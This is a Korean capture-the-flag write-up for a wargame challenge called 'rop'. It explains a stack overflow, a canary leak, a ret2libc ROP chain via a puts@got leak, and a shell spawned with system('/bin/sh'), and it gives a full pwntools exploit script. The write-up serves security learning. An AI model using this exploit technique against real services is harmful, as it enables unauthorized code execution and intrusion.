---
title: "rop"
date: 2026-12-05
summary: "rop 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-04
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/rop-42c830f66e3d8073aed1ca6c2d3f3858
---
# Structure
![main()](db69a60822.png)
0x30 크기의 버퍼를 생성한 후에 0x100 크기의 입력 값을 read() 함수로 입력 받고 해당 버퍼를 문자열로 출력한다.<br>이전과 마찬가지로 0x100 크기의 입력을 read() 함수를 통해 입력 받는다.
![checksec](24a708650f.png)
PIE, Full RELRO를 제외한 보호 기법들이 걸려있다.
# Vuln
해당 코드에서 bof가 발생하며, 카나리 앞 \\x00 바이트를 다른 값으로 덮어 씌운다면 카나리를 릭할 수 있다.
카나리를 릭하고 카나리를 이용하며 리턴 주소를 조작하고 ROP 가젯들을 이용하여 puts 함수의 주소를 알아내 libc의 오프셋과 뺀다면 libc 베이스 주소를 알아낼 수 있다.
libc 베이스 주소와 libc에서 system() 함수의 오프셋을 구해 더하면 system() 함수의 주소를 알 수 있고, “/bin/sh” 문자열도 검색하여 베이스 주소와 더하면 스택의 주소를 알 수 있다.
해당 주소들과 가젯들을 이용하여 system(”/bin/sh”)로 쉘을 실행할 수 있다.
# Exploit
![disass canary](b08c3c5bee.png)
위 코드는 카나리를 스택에 넣는 과정으로, `rbp-0x8` 위치에 넣은 것을 알 수 있다.
![disass input buf](5be831229d.png)
위 코드는 read() 함수를 통해 버퍼에 값을 넣는 코드로, `rbp-0x40`에 입력 값을 넣어 buf의 위치는 `rbp-0x40`인 것을 알 수 있다.
```python
from pwn import *

context.arch = 'amd64'

# p = process('./rop')
p = remote(HOST, PORT)
e = ELF('./rop')
libc = ELF('./libc.so.6')

main = p64(e.sym['main'])
puts_plt = p64(e.plt['puts'])
puts_got = p64(e.got['puts'])
puts_off = libc.sym['puts']
system_off = libc.sym['system']
binsh_off = next(libc.search(b'/bin/sh'))
pop_rdi_ret = p64(0x400853)
ret = p64(0x400596)

# canary leak
p.sendlineafter(b'Buf: ', b'A'*0x38)
p.recvline()
canary = b'\x00' + p.recvn(7)

# print puts() got addr
payload1 = (b'A'*0x38)+canary+(b'A'*0x8)+pop_rdi_ret+puts_got+puts_plt+main
p.sendlineafter(b'Buf: ', payload1)

# get libc_base
puts_addr = u64(p.recvn(6).ljust(8, b'\x00'))
libc_base = puts_addr - puts_off
system_addr = p64(libc_base + system_off)
binsh_addr = p64(libc_base + binsh_off)

# exploit system("/bin/sh")
payload2 = (b'A'*0x38)+canary+(b'A'*0x8)+pop_rdi_ret+binsh_addr+ret+system_addr
p.sendlineafter(b'Buf: ', payload2)
p.interactive()
```
따라서 첫 번째 입력에서는 카나리를 릭하기 위해 버퍼와 카나리 간격을 패딩하여 입력한다.<br>해당 값이 출력되면 카나리가 노출되어 릭할 수 있다.
두 번째 입력에서는 bof와 카나리를 이용하여 puts() 함수의 got에 저장된 주소를 릭하기 위해 ROP 가젯들을 이용해 puts@plt(puts@got)를 실행시켜주고 main() 함수로 돌아갈 수 있도록 한다.<br>노출된 puts() 함수의 주소를 libc에서 찾은 오프셋으로 빼주면 libc base 주소를 알 수 있고, libc에서 얻은 system() 함수 오프셋과 “/bin/sh” 문자열 오프셋을 더하여 실제 주소를 얻을 수 있다.
세 번째 입력에서는 얻은 함수들을 이용하여 ROP 가젯을 이용해 system(”/bin/sh”)을 실행시켜 쉘을 실행시키는 코드이다.
따라서 해당 코드를 실행시키면
![](c1f9a380a4.png)
플래그를 얻을 수 있다.
# Notes
다른 함수는 물론 main() 함수도 사용할 수 있기에 여러 번 실행이 가능하다.
rop 체인에서 함수 호출 바로 다음 스택이 리턴 값이 되는 이유는, call이 아닌 일반 함수 호출이기 때문에 함수의 프롤로그, 에필로그만 진행하고 return 주소는 다음 스택이 된다.<br>call 명령어가 return address를 push하는데, ROP는 해당 명령어를 사용하지 않아 다음 스택이 return 주소로 연쇄적으로 작동할 수 있다.
<empty-block/>
